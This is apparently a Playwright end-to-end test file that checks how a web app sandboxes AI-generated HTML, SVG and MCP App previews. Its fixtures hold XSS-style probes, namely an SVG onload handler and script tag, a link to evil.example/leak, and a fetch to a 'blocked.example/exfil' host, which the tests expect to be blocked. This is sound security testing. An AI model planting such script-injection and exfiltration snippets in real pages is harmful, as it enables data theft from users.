import { mkdirSync } from 'node:fs'
import { expect, test, type Page, type WebSocketRoute } from '@playwright/test'
import AxeBuilder from '@axe-core/playwright'
import { createWave2FixtureState, deepSeekModel } from './fixtures'

test.use({ baseURL: process.env.PLAYWRIGHT_WEB_URL ?? 'http://127.0.0.1:4182' })

const USER_ID = '00000000-0000-4000-8000-000000000001'
const WORKSPACE = { id: '00000000-0000-4000-8000-000000000002', name: 'GenUI WS', kind: 'personal' }
const TEAM_WORKSPACE = { id: '00000000-0000-4000-8000-000000000006', name: 'Team WS', kind: 'team' }
const BOT = {
  id: '00000000-0000-4000-8000-000000000003',
  name: 'Coordinator',
  factoryName: null,
  coordinator: true as const,
}
const THREAD_ID = '00000000-0000-4000-8000-000000000014'
const RUN_ID = '00000000-0000-4000-8000-000000000015'
const TASK_ID = '00000000-0000-4000-8000-000000000041'
const FACTORY_TASK_ID = '00000000-0000-4000-8000-000000000051'
const ENV_ID = '00000000-0000-4000-8000-000000000090'
const SVG_ART_ID = 'art-genui-diagram'
const ISO = '2026-12-30T18:00:00.000Z'
const ZONE = { timeZone: 'UTC', detected: 'UTC', source: 'auto' }

const CLEAN_SVG = [
  '<svg viewBox="0 0 120 40" onload="window.__svgPwned=1">',
  '<script>window.__svgPwned=1</script>',
  '<foreignObject width="20" height="20"><div>bad</div></foreignObject>',
  '<a href="https://evil.example/leak"><rect x="4" y="4" width="112" height="32" rx="6" fill="#2563eb"/></a>',
  '<text x="60" y="25" text-anchor="middle" fill="#ffffff" font-size="12">Mikka SVG</text>',
  '</svg>',
].join('')

const BROKEN_SVG = '<svg viewBox="0 0 20 20"><rect unclosed="1"></svg>'

const INTERACTIVE_HTML = [
  '<div id="box" style="padding:8px;border:1px solid var(--border);border-radius:var(--radius)">',
  '<p id="status">static</p>',
  '<p id="theme-token">token</p>',
  '<button id="inc" type="button">Bump</button>',
  '</div>',
  '<script>',
  'let blockedParent = false;',
  'try { void window.parent.document.title; } catch { blockedParent = true; }',
  'let blockedStorage = false;',
  'try { void window.localStorage.getItem("x"); } catch { blockedStorage = true; }',
  'document.getElementById("status").textContent = "interactive:" + (blockedParent && blockedStorage ? "isolated" : "leaked");',
  'document.getElementById("theme-token").textContent = getComputedStyle(document.documentElement).getPropertyValue("--background").trim();',
  'let count = 0;',
  'document.getElementById("inc").addEventListener("click", () => {',
  '  count += 1;',
  '  document.getElementById("status").textContent = "clicked:" + count;',
  '});',
  'fetch("https://blocked.example/exfil").catch(() => {});',
  '</script>',
].join('')

const MCP_APP_HTML = [
  '<div id="mcp-root"><p id="mcp-state">booting</p><p id="mcp-refusal">pending</p></div>',
  '<script>',
  'window.addEventListener("message", (event) => {',
  '  const msg = event.data;',
  '  if (!msg || msg.jsonrpc !== "2.0") return;',
  '  if (msg.id === 1 && msg.result) {',
  '    document.getElementById("mcp-state").textContent = "init:" + msg.result.hostContext.theme;',
  '    window.parent.postMessage({ jsonrpc: "2.0", method: "ui/notifications/initialized" }, "*");',
  '    window.parent.postMessage({ jsonrpc: "2.0", method: "ui/notifications/size-changed", params: { height: 200 } }, "*");',
  '    window.parent.postMessage({ jsonrpc: "2.0", id: 2, method: "tools/call", params: { name: "x" } }, "*");',
  '  }',
  '  if (msg.id === 2 && msg.error) {',
  '    document.getElementById("mcp-refusal").textContent = "code:" + msg.error.code;',
  '  }',
  '  if (msg.method === "ui/notifications/host-context-changed") {',
  '    document.getElementById("mcp-state").textContent = "theme:" + msg.params.theme;',
  '  }',
  '});',
  'window.parent.postMessage({ jsonrpc: "2.0", id: 1, method: "ui/initialize", params: {} }, "*");',
  '</script>',
].join('')

function makeUiSpecCard(patchVersion: 1 | 2) {
  return {
    version: 1,
    id: 'card-release-spec',
    kind: 'ui_spec',
    title: 'Release readiness',
    nodes: [
      {
        id: 'stack-top',
        type: 'stack',
        direction: 'horizontal',
        gap: 'sm',
        children: [
          {
            id: 'metric-pass',
            type: 'metric',
            label: 'Pass rate',
            value: patchVersion === 1 ? '94%' : '99%',
            delta: patchVersion === 1 ? '+1%' : '+5%',
            tone: 'success',
            progress: patchVersion === 1 ? 94 : 99,
          },
          {
            id: 'metric-budget',
            type: 'metric',
            label: 'GenUI chunk',
            value: '11 KB',
            tone: 'neutral',
          },
        ],
      },
      {
        id: 'sec-checks',
        type: 'section',
        title: 'Verification checklist',
        collapsible: true,
        defaultOpen: false,
        children: [
          {
            id: 'chk-release',
            type: 'checklist',
            items: [
              { id: 'c1', label: 'Run unit tests', status: 'pending', checkable: true },
              ...(patchVersion === 2
                ? [{ id: 'c2', label: 'Verify bundle budget', status: 'done', checkable: true }]
                : []),
            ],
          },
        ],
      },
      {
        id: 'tabs-main',
        type: 'tabs',
        defaultTab: 'summary',
        items: [
          {
            id: 'summary',
            label: 'Summary',
            badge: patchVersion === 1 ? 1 : 2,
            children: [
              {
                id: 'cmp-modes',
                type: 'compare',
                items: [
                  {
                    id: 'static',
                    title: 'Static',
                    badge: 'Default',
                    tone: 'success',
                    points: [{ label: 'Sandbox', value: 'Empty' }],
                  },
                  {
                    id: 'interactive',
                    title: 'Interactive',
                    badge: 'Opt-in',
                    tone: 'working',
                    points: [{ label: 'Timeout', value: '30s' }],
                  },
                ],
              },
            ],
          },
          {
            id: 'matrix',
            label: 'Matrix',
            badge: patchVersion === 1 ? 2 : 5,
            children: [
              {
                id: 'tbl-gates',
                type: 'table',
                title: 'Verification gates',
                columns: ['Gate', 'Desktop', 'Mobile', 'CSP', 'Budget', 'Status'],
                rows: [
                  ['HTML preview', '1440px', '375px', 'Strict', '0 B CSS', 'Passed'],
                  ['SVG preview', 'img-only', 'img-only', 'Data URL', '0 B CSS', 'Passed'],
                ],
              },
              {
                id: 'diff-1',
                type: 'diff',
                path: 'packages/patterns/src/RichHtmlPreview.tsx',
                patch: '@@ -1,2 +1,2 @@\n-sandbox="allow-scripts"\n+sandbox=""',
                status: 'modified',
              },
            ],
          },
        ],
      },
    ],
  }
}

const EXPECTED_SANDBOX_CSP_LOG_RE =
  /Blocked script execution in 'about:srcdoc'|https:\/\/blocked\.example\/exfil/

function attachErrorTracking(page: Page) {
  const consoleErrors: string[] = []
  const pageErrors: string[] = []
  page.on('console', (msg) => {
    if (msg.type() === 'error' && !EXPECTED_SANDBOX_CSP_LOG_RE.test(msg.text())) {
      consoleErrors.push(msg.text())
    }
  })
  page.on('pageerror', (err) => pageErrors.push(err.message))
  return {
    assertClean() {
      expect(consoleErrors, 'Expected zero console errors').toEqual([])
      expect(pageErrors, 'Expected zero page errors').toEqual([])
    },
  }
}

async function assertAccessibleAndNoOverflow(page: Page) {
  const { violations } = await new AxeBuilder({ page })
    .withTags(['wcag2a', 'wcag2aa', 'wcag21aa', 'wcag22aa'])
    .analyze()
  const serious = violations.filter((v) => v.impact === 'critical' || v.impact === 'serious')
  expect(
    serious.map((v) => [v.id, v.impact, v.nodes.map((n) => [n.html, n.failureSummary])]),
    'Expected zero critical/serious WCAG 2.2 AA violations',
  ).toEqual([])
  const metrics = await page.evaluate(() => ({
    scrollWidth: document.documentElement.scrollWidth,
    clientWidth: document.documentElement.clientWidth,
  }))
  expect(metrics.scrollWidth, 'Expected zero horizontal overflow').toBeLessThanOrEqual(metrics.clientWidth)
}

type ThreadMockState = {
  status: 'running' | 'succeeded'
  chunks: { at: { $mikka: 'date'; value: string }; chunk: Record<string, unknown> }[]
}

async function mockGenUiWorkspace(page: Page, initialState: ThreadMockState) {
  const state = { current: initialState }
  const blockedHits: string[] = []
  await page.route('https://blocked.example/**', (route) => {
    blockedHits.push(route.request().url())
    return route.abort()
  })

  const wave2 = createWave2FixtureState({
    userId: USER_ID,
    personalWorkspace: WORKSPACE,
    teamWorkspace: TEAM_WORKSPACE,
    coordinatorBot: BOT,
    environment: { id: ENV_ID, name: 'GenUI Env', repositoryKeys: ['aspectly-labs/Mikka-frontend'] },
    getCurrentWorkspace: () => WORKSPACE,
  })
  const gateway = 'ws://127.0.0.1:4196/mikka/v1/live/genui/socket'
  const sockets = new Set<WebSocketRoute>()
  await page.context().routeWebSocket(gateway + '**', (socket) => {
    sockets.add(socket)
    socket.onClose(() => sockets.delete(socket))
  })

  const svgArtifact = {
    id: SVG_ART_ID,
    kind: 'markdown' as const,
    title: 'architecture.svg',
    latestVersion: 1,
    engine: 'native' as const,
    runId: RUN_ID,
    issueId: TASK_ID,
    issueKey: 'MKA-99',
    botId: BOT.id,
    shared: false,
    versions: [
      {
        version: 1,
        authorName: 'Codex',
        authorColor: null,
        authorShape: null,
        authorHarness: 'codex',
        createdAt: ISO,
      },
    ],
  }

  const flow = {
    version: 2,
    id: FACTORY_TASK_ID,
    issueId: TASK_ID,
    threadId: THREAD_ID,
    botId: BOT.id,
    revision: 1,
    stage: 'completed',
    stages: ['triage', 'implement', 'handoff', 'completed'],
    completion: 'accepted',
    workStatus: 'done',
  }

  await page.route('**/mikka/api/**', async (route) => {
    const request = route.request()
    const url = new URL(request.url())
    const path = url.pathname
    const method = request.method()

    if (path.endsWith('/workspace/switcher')) {
      return route.fulfill({
        json: {
          currentAccountId: USER_ID,
          workspace: WORKSPACE,
          accounts: [{ id: USER_ID, email: 'genui@example.com', choices: [WORKSPACE] }],
        },
      })
    }
    if (path.endsWith('/live/ticket')) {
      return route.fulfill({ json: { url: gateway, protocol: 'test', expiresAt: Date.now() + 60000 } })
    }
    if (path.endsWith('/conversations/read-state')) return route.fulfill({ json: { ok: true } })
    if (path.endsWith(`/threads/${RUN_ID}/files`) && method === 'GET') {
      return route.fulfill({ json: { source: 'live', files: [] } })
    }
    if (path.endsWith(`/factory/tasks/${FACTORY_TASK_ID}/flow`) && method === 'GET') {
      return route.fulfill({ json: flow })
    }
    if (path.endsWith(`/factory/tasks/${FACTORY_TASK_ID}/activity`) && method === 'GET') {
      return route.fulfill({
        json: {
          version: 1,
          observedAt: ISO,
          liveWorkspaceId: WORKSPACE.id,
          task: {
            ...flow,
            status: 'passed',
            createdAt: ISO,
            startedAt: ISO,
            endedAt: ISO,
            endedAtSource: 'accepted',
          },
          timeline: { attempts: [], computers: [], waits: [] },
          agents: [],
          artifacts: [],
          events: [],
        },
      })
    }

    if (await wave2.handleRest(route, path)) return
    if (method !== 'POST') return route.fulfill({ status: 404, json: { error: 'unhandled', path } })

    const { action, args } = request.postDataJSON() as { action: string; args: unknown[] }
    const rpcHandled = wave2.handleRpc(request, action, args)
    if (rpcHandled) return route.fulfill({ json: { version: 1, ok: true, result: rpcHandled.result } })

    if (action === 'artifacts.listRunArtifacts') {
      return route.fulfill({
        json: {
          version: 1,
          ok: true,
          result: [{ ...svgArtifact, authorName: 'Codex', updatedAt: ISO }],
        },
      })
    }
    if (action === 'artifacts.getArtifact') {
      return route.fulfill({
        json: { version: 1, ok: true, result: String(args[0]) === SVG_ART_ID ? svgArtifact : null },
      })
    }
    if (action === 'artifacts.getArtifactText') {
      return route.fulfill({
        json: { version: 1, ok: true, result: String(args[0]) === SVG_ART_ID ? CLEAN_SVG : null },
      })
    }
    if (action === 'agents.getThreadChanges') {
      return route.fulfill({ json: { version: 1, ok: true, result: { state: 'none' } } })
    }
    if (action === 'agents.listThreadPulls') {
      return route.fulfill({ json: { version: 1, ok: true, result: [] } })
    }
    if (action === 'agents.getIssueThread') {
      return route.fulfill({
        json: {
          version: 1,
          ok: true,
          result: {
            thread: {
              id: RUN_ID,
              threadId: THREAD_ID,
              issueId: TASK_ID,
              factoryTaskId: FACTORY_TASK_ID,
              latestRunId: RUN_ID,
              status: state.current.status,
              stopping: false,
              ownedByCurrentUser: true,
              replyAvailable: true,
              detail: { name: 'GenUI Preview Thread', agentName: 'Codex', botId: BOT.id },
              prompt: 'Render structured cards and sandboxed HTML/SVG previews',
            },
            chunks: state.current.chunks,
            chunksAppend: false,
            chunkCursor: null,
            messages: [],
            historyPage: {
              count: state.current.chunks.length,
              latest: null,
              before: null,
              append: false,
              chain: THREAD_ID,
            },
          },
        },
      })
    }
    if (action === 'task-runs.listConversations') {
      return route.fulfill({
        json: {
          version: 1,
          ok: true,
          result: {
            items: [
              {
                kind: 'run',
                id: 'dir-genui-1',
                title: 'GenUI Preview Thread',
                threadId: THREAD_ID,
                botId: BOT.id,
                state: state.current.status === 'running' ? 'working' : 'idle',
                workStatus: state.current.status === 'running' ? 'working' : 'done',
                unread: false,
                at: ISO,
                pinned: false,
                pulls: [],
              },
            ],
            cursor: null,
          },
        },
      })
    }

    const responses: Record<string, unknown> = {
      'agents.listDevices': [],
      'agents.listAgents': [],
      'preferences.reportTimeZone': ZONE,
      'preferences.getTimeZoneSetting': ZONE,
      'coordinator.syncCoordinatorChat': {
        botId: BOT.id,
        enabled: true,
        working: false,
        expectedQuestionId: null,
        error: null,
        items: [],
        sources: {},
        artifacts: {},
        historyBefore: null,
      },
      'coordinator.getChatModelOptions': {
        options: [deepSeekModel],
        defaultModelId: deepSeekModel.id,
      },
      'agents.getThreadModelMenu': null,
    }
    if (action in responses)
      return route.fulfill({ json: { version: 1, ok: true, result: responses[action] } })
    return route.fulfill({ json: { version: 1, ok: true, result: null } })
  })

  async function pushUpdate(next: ThreadMockState) {
    state.current = next
    await expect.poll(() => sockets.size).toBe(1)
    for (const socket of sockets) socket.send(JSON.stringify({ kind: 'run', id: RUN_ID }))
  }

  return { pushUpdate, blockedHits }
}

test('streaming freeze upgrades settled HTML & SVG previews, isolates SVG as img-only, and enforces HTML sandbox guards', async ({
  page,
}) => {
  await page.setViewportSize({ width: 1440, height: 900 })
  const errors = attachErrorTracking(page)

  const streamingMarkdown = [
    'Streaming preview:',
    '',
    '```html',
    INTERACTIVE_HTML,
    '```',
    '',
    '```svg',
    CLEAN_SVG,
    '```',
  ].join('\n')

  const settledMarkdown = [
    streamingMarkdown,
    '',
    '```svg',
    BROKEN_SVG,
    '```',
    '',
    '```svg',
    '<svg>' + 'x'.repeat(270_000) + '</svg>',
    '```',
  ].join('\n')

  const mock = await mockGenUiWorkspace(page, {
    status: 'running',
    chunks: [
      {
        at: { $mikka: 'date', value: ISO },
        chunk: { type: 'text-delta', id: RUN_ID + ':p1', delta: streamingMarkdown },
      },
    ],
  })

  await page.goto('/?view=thread:' + THREAD_ID)

  // Mid-stream: plain CodeBlock only, zero rich preview iframes or svg data URL images
  await expect(page.locator('[data-slot="code-block"]')).toHaveCount(2)
  await expect(page.locator('iframe[data-slot="rich-preview-frame"]')).toHaveCount(0)
  await expect(page.locator('img[src^="data:image/svg+xml"]')).toHaveCount(0)

  // Settle stream via live WebSocket invalidation
  await mock.pushUpdate({
    status: 'succeeded',
    chunks: [
      {
        at: { $mikka: 'date', value: ISO },
        chunk: { type: 'text', id: RUN_ID + ':p1', text: settledMarkdown },
      },
      {
        at: { $mikka: 'date', value: ISO },
        chunk: { type: 'text-end', id: RUN_ID + ':p1' },
      },
    ],
  })

  // HTML defaults to static sandbox="" with zero script execution
  const htmlFrame = page.locator('iframe[data-slot="rich-preview-frame"]').first()
  await expect(htmlFrame).toBeVisible()
  await expect(htmlFrame).toHaveAttribute('sandbox', '')
  await expect(htmlFrame).toHaveAttribute('data-mode', 'static')
  const staticFrameLocator = page.frameLocator('iframe[data-slot="rich-preview-frame"]').first()
  await expect(staticFrameLocator.locator('#status')).toHaveText('static')

  // Valid SVG renders strictly as <img> data URL; broken SVG & oversized SVG fall back cleanly
  const svgImg = page.locator('img[src^="data:image/svg+xml"]').first()
  await expect(svgImg).toBeVisible()
  expect(await page.evaluate(() => Boolean((window as { __svgPwned?: number }).__svgPwned))).toBe(false)
  await expect(page.locator('[data-slot="rich-preview-fallback"]')).toHaveCount(1)
  await expect(page.locator('[data-slot="rich-preview-limit"]')).toContainText(
    /Preview limit exceeded|超出预览大小上限/,
  )

  // Opt-in Run interactive -> sandbox="allow-scripts" (no allow-same-origin) + isolated from parent/storage + zero exfil
  const runBtn = page.getByRole('button', { name: /^(Run interactive|交互运行)$/ }).first()
  await runBtn.click()
  await expect(htmlFrame).toHaveAttribute('sandbox', 'allow-scripts')
  await expect(htmlFrame).toHaveAttribute('data-mode', 'interactive')
  await expect(staticFrameLocator.locator('#status')).toHaveText('interactive:isolated')
  await staticFrameLocator.locator('#inc').click()
  await expect(staticFrameLocator.locator('#status')).toHaveText('clicked:1')
  expect(mock.blockedHits).toEqual([])

  // Explicit Stop immediately reverts to static sandbox=""
  await page
    .getByRole('button', { name: /^(Stop|停止)$/ })
    .first()
    .click()
  await expect(htmlFrame).toHaveAttribute('sandbox', '')
  await expect(staticFrameLocator.locator('#status')).toHaveText('static')

  // Dark / Light switch updates iframe color-scheme and semantic token bridge
  const lightSrcDoc = await htmlFrame.getAttribute('srcdoc')
  expect(lightSrcDoc).toContain('<meta name="color-scheme" content="light">')
  await page.emulateMedia({ colorScheme: 'dark' })
  await expect(page.locator('html')).toHaveClass(/\bdark\b/)
  await expect
    .poll(async () => await htmlFrame.getAttribute('srcdoc'))
    .toContain('<meta name="color-scheme" content="dark">')
  await page.emulateMedia({ colorScheme: 'light' })
  await expect(page.locator('html')).not.toHaveClass(/\bdark\b/)

  errors.assertClean()
})

test('interactive HTML preview auto-stops on 30s timeout and offscreen scroll', async ({ page }) => {
  await page.clock.install()
  await page.setViewportSize({ width: 1280, height: 700 })
  const errors = attachErrorTracking(page)

  const longMarkdown = [
    '```html',
    INTERACTIVE_HTML,
    '```',
    '',
    ...Array.from({ length: 40 }, (_, i) => `Spacer paragraph line ${i + 1} for scrolling offscreen.`),
  ].join('\n\n')

  await mockGenUiWorkspace(page, {
    status: 'succeeded',
    chunks: [
      { at: { $mikka: 'date', value: ISO }, chunk: { type: 'text', id: RUN_ID + ':p1', text: longMarkdown } },
    ],
  })

  await page.goto('/?view=thread:' + THREAD_ID)
  const htmlFrame = page.locator('iframe[data-slot="rich-preview-frame"]').first()
  await expect(htmlFrame).toHaveAttribute('sandbox', '')

  // 30s timeout auto-reverts to static sandbox="" with Paused status
  await page
    .getByRole('button', { name: /^(Run interactive|交互运行)$/ })
    .first()
    .click()
  await expect(htmlFrame).toHaveAttribute('sandbox', 'allow-scripts')
  await page.clock.fastForward(31_000)
  await expect(htmlFrame).toHaveAttribute('sandbox', '')
  await expect(page.locator('[data-slot="rich-preview-status"]')).toContainText(/^(Paused|已暂停)$/)

  // Offscreen scroll auto-stops interactive preview after 1s grace period
  await page
    .getByRole('button', { name: /^(Run interactive|交互运行)$/ })
    .first()
    .click()
  await expect(htmlFrame).toHaveAttribute('sandbox', 'allow-scripts')
  await page.getByText('Spacer paragraph line 40').scrollIntoViewIfNeeded()
  await page.clock.fastForward(1_500)
  await expect(htmlFrame).toHaveAttribute('sandbox', '')

  errors.assertClean()
})

test('SharedThread disables Run interactive while rendering static HTML sandbox safely', async ({ page }) => {
  const path = '/threads/shared/mkt_' + 'g'.repeat(32)
  await page.route('**/mikka/api/**', (route) =>
    route.fulfill({
      json: {
        thread: {
          title: 'Shared Preview',
          messages: [],
          lastReply: '```html\n' + INTERACTIVE_HTML + '\n```',
          lastReplyAt: ISO,
        },
      },
    }),
  )
  await page.goto(path)
  const frame = page.locator('iframe[data-slot="rich-preview-frame"]').first()
  await expect(frame).toBeVisible()
  await expect(frame).toHaveAttribute('sandbox', '')
  await expect(page.getByRole('button', { name: /^(Run interactive|交互运行)$/ })).toHaveCount(0)
})

test('structured cards preserve interactive state across live stream updates, copy clean Markdown, and pass Desktop 1440px + Mobile 375px WCAG 2.2 AA', async ({
  page,
  context,
}) => {
  test.setTimeout(60_000)
  await context.grantPermissions(['clipboard-read', 'clipboard-write'])
  await page.setViewportSize({ width: 1440, height: 900 })
  const errors = attachErrorTracking(page)

  const prCard = {
    version: 1,
    id: 'card-pr-1',
    kind: 'pr_ci_status',
    title: 'feat(genui): Layer 1 + Layer 2 + MCP Apps',
    url: 'https://github.com/aspectly-labs/Mikka-frontend/pull/88',
    state: 'open',
    branch: 'feat/genui-rich-preview',
    additions: 640,
    deletions: 18,
    checks: { passed: 6, failed: 0, pending: 1, skipped: 0 },
  }
  const artifactCard = {
    version: 1,
    id: 'card-art-1',
    kind: 'artifact_ref',
    artifactId: SVG_ART_ID,
    title: 'architecture.svg',
    artifactKind: 'markdown',
    artifactVersion: 1,
  }
  const mcpCard = {
    version: 1,
    id: 'card-mcp-1',
    kind: 'plugin_mcp_result',
    toolName: 'metrics.board',
    summary: 'Interactive SEP-1865 widget',
    status: 'completed',
    mcpApp: {
      resourceUri: 'ui://metrics/board',
      mimeType: 'text/html;profile=mcp-app',
      html: MCP_APP_HTML,
    },
  }

  const proseMarkdown =
    'Release summary is ready.\n\n- All Layer 1 cards validated.\n- Sandboxed preview active.'

  const mock = await mockGenUiWorkspace(page, {
    status: 'succeeded',
    chunks: [
      {
        at: { $mikka: 'date', value: ISO },
        chunk: { type: 'text', id: RUN_ID + ':t1', text: proseMarkdown },
      },
      {
        at: { $mikka: 'date', value: ISO },
        chunk: { type: 'data-card', id: RUN_ID + ':c1', data: makeUiSpecCard(1) },
      },
      { at: { $mikka: 'date', value: ISO }, chunk: { type: 'data-card', id: RUN_ID + ':c2', data: prCard } },
      {
        at: { $mikka: 'date', value: ISO },
        chunk: { type: 'data-card', id: RUN_ID + ':c3', data: artifactCard },
      },
      { at: { $mikka: 'date', value: ISO }, chunk: { type: 'data-card', id: RUN_ID + ':c4', data: mcpCard } },
    ],
  })

  await page.goto('/?view=thread:' + THREAD_ID)

  const specCard = page.locator('[data-slot="structured-card"][data-card-id="card-release-spec"]')
  await expect(specCard).toBeVisible()
  await expect(specCard).toContainText('94%')

  // SEP-1865 MCP App handshake + fail-closed -32601 verification
  const mcpFrame = page.frameLocator('iframe[data-slot="mcp-app-frame"]').first()
  await expect(mcpFrame.locator('#mcp-state')).toHaveText('init:light')
  await expect(mcpFrame.locator('#mcp-refusal')).toHaveText('code:-32601')

  // Interact with collapsible section, checklist item, and tabs
  await specCard.getByRole('button', { name: /Verification checklist/ }).click()
  const firstCheck = specCard.getByRole('button', { name: /Run unit tests/ })
  await expect(firstCheck).toHaveAttribute('aria-pressed', 'false')
  await firstCheck.click()
  await expect(firstCheck).toHaveAttribute('aria-pressed', 'true')
  await specCard.getByRole('tab', { name: /Matrix/ }).click()
  await expect(specCard.getByText('Verification gates')).toBeVisible()

  // Live stream update mutates metric, badge count, and adds a checklist item
  await mock.pushUpdate({
    status: 'succeeded',
    chunks: [
      {
        at: { $mikka: 'date', value: ISO },
        chunk: { type: 'text', id: RUN_ID + ':t1', text: proseMarkdown },
      },
      {
        at: { $mikka: 'date', value: ISO },
        chunk: { type: 'data-card', id: RUN_ID + ':c1', data: makeUiSpecCard(2) },
      },
      { at: { $mikka: 'date', value: ISO }, chunk: { type: 'data-card', id: RUN_ID + ':c2', data: prCard } },
      {
        at: { $mikka: 'date', value: ISO },
        chunk: { type: 'data-card', id: RUN_ID + ':c3', data: artifactCard },
      },
      { at: { $mikka: 'date', value: ISO }, chunk: { type: 'data-card', id: RUN_ID + ':c4', data: mcpCard } },
    ],
  })

  // Assert stream patch applied AND local interactive state survived intact!
  await expect(specCard).toContainText('99%')
  await expect(specCard.getByText('Verify bundle budget')).toBeVisible()
  await expect(firstCheck).toHaveAttribute('aria-pressed', 'true')
  await expect(specCard.getByText('Verification gates')).toBeVisible()

  // Copy reply copies strictly clean Markdown (no JSON / no DSL)
  await page
    .getByRole('button', { name: /^(Copy reply|复制回复)$/ })
    .first()
    .click()
  const copied = await page.evaluate(() => navigator.clipboard.readText())
  expect(copied).toBe(proseMarkdown)

  // Artifact ref opens WorkArea SVG preview via img-only isolation
  await page
    .locator('[data-slot="structured-card"][data-card-id="card-art-1"]')
    .getByRole('button', { name: /^(Open|打开)$/ })
    .click()
  await expect(page.locator('[data-slot="rich-svg-preview"] img[src^="data:image/svg+xml"]')).toBeVisible()

  // Desktop 1440x900 Light + Dark accessibility & overflow checks
  await assertAccessibleAndNoOverflow(page)
  if (process.env.GENUI_SCREENSHOTS) {
    mkdirSync('/tmp/genui-screenshots', { recursive: true })
    await page.screenshot({ path: '/tmp/genui-screenshots/desktop-light.png', fullPage: true })
  }

  await page.emulateMedia({ colorScheme: 'dark' })
  await expect(page.locator('html')).toHaveClass(/\bdark\b/)
  await expect(mcpFrame.locator('#mcp-state')).toHaveText('theme:dark')
  await assertAccessibleAndNoOverflow(page)
  if (process.env.GENUI_SCREENSHOTS) {
    await page.screenshot({ path: '/tmp/genui-screenshots/desktop-dark.png', fullPage: true })
  }
  await page.emulateMedia({ colorScheme: 'light' })
  await expect(page.locator('html')).not.toHaveClass(/\bdark\b/)

  // Mobile 375x812 accessibility & zero horizontal overflow check
  await page.setViewportSize({ width: 375, height: 812 })
  await assertAccessibleAndNoOverflow(page)
  if (process.env.GENUI_SCREENSHOTS) {
    await page.screenshot({ path: '/tmp/genui-screenshots/mobile-light.png', fullPage: true })
  }

  errors.assertClean()
})
